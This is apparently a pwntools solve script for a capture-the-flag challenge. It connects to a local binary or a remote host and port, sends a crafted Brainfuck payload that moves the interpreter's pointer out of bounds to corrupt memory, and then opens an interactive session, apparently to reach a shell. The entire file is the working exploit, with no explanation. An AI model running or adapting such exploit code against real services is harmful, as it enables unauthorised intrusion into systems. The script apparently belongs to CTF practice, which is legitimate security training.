from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./chall"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

chall = conn()

def sla(rgx, _data):
    chall.sendlineafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = b'<<<<<<<<-'
    payload += b'[-' + b'[' + b'+' * 0x31 + b'>' * 8 + b']' + b'>' * 8 + b'+]'
    print(hex(len(payload)))
    print(payload)
    sla(b'Enter bf code:', payload)
    check()

if __name__ == "__main__":
    main()
